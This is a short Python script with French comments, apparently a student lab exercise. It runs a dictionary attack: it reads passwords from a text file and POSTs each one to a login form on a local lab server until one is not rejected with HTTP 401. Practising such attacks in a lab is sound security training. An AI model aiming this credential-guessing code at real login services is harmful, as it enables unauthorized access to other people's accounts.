#ZAYD BOUALI

from flask import Flask, redirect, request, url_for


# URL cible 
LAB_LOGIN_URL = "http://127.0.0.1:5057/login"
# Fichier contenant les mdps
FILENAME = "passwords.txt"


from typing import List, Optional
# biblioteque utilise pour envoyer des requet 
import requests

# Charge les mots de passe depuis un fichier txt et supprime les lignes vides.
def get_passwords(filename: str) -> List[str]:
    """
    Lit le fichier texte et retourne la liste des mots de passe nettoyés.
    """
    with open(filename, "r", encoding="utf-8") as file:
        # enleve espace et ligne vide
        return [line.strip() for line in file if line.strip()]

# Envoie une requête POST avec le mot de passe courant et vérifie la réponse.
def make_request_with_password(url: str, password: str) -> Optional[str]:
    """
    Envoie une requête POST avec le paramètre 'password'.
    Retourne None si le code HTTP est 401, sinon retourne le mot de passe.
    """
    # Simulation du test de connexion en envoyant le mot de passe au serveur.
    response = requests.post(url, data={"password": password})

    # Si le serveur refuse l'accès, cela signifie que ce mot de passe est incorrect.
    if response.status_code == 401:
        return None
    return password

# parcours la liste et teste chaque mot de passe.
def main():
    # lire tout mdp
    passwords = get_passwords(FILENAME)

    print(f"[*] {len(passwords)} mots de passe ")

    # Test chaque mdp jusqu a trouve le mdp correct
    for pwd in passwords:
        print(f"Test mot de passe : {pwd}")
        result = make_request_with_password(LAB_LOGIN_URL, pwd)

        if result:
            print("\nMot de passe trouve", result)
            break
    else:
        print("\nmod de passe non trouve")

if __name__ == "__main__":
    main()


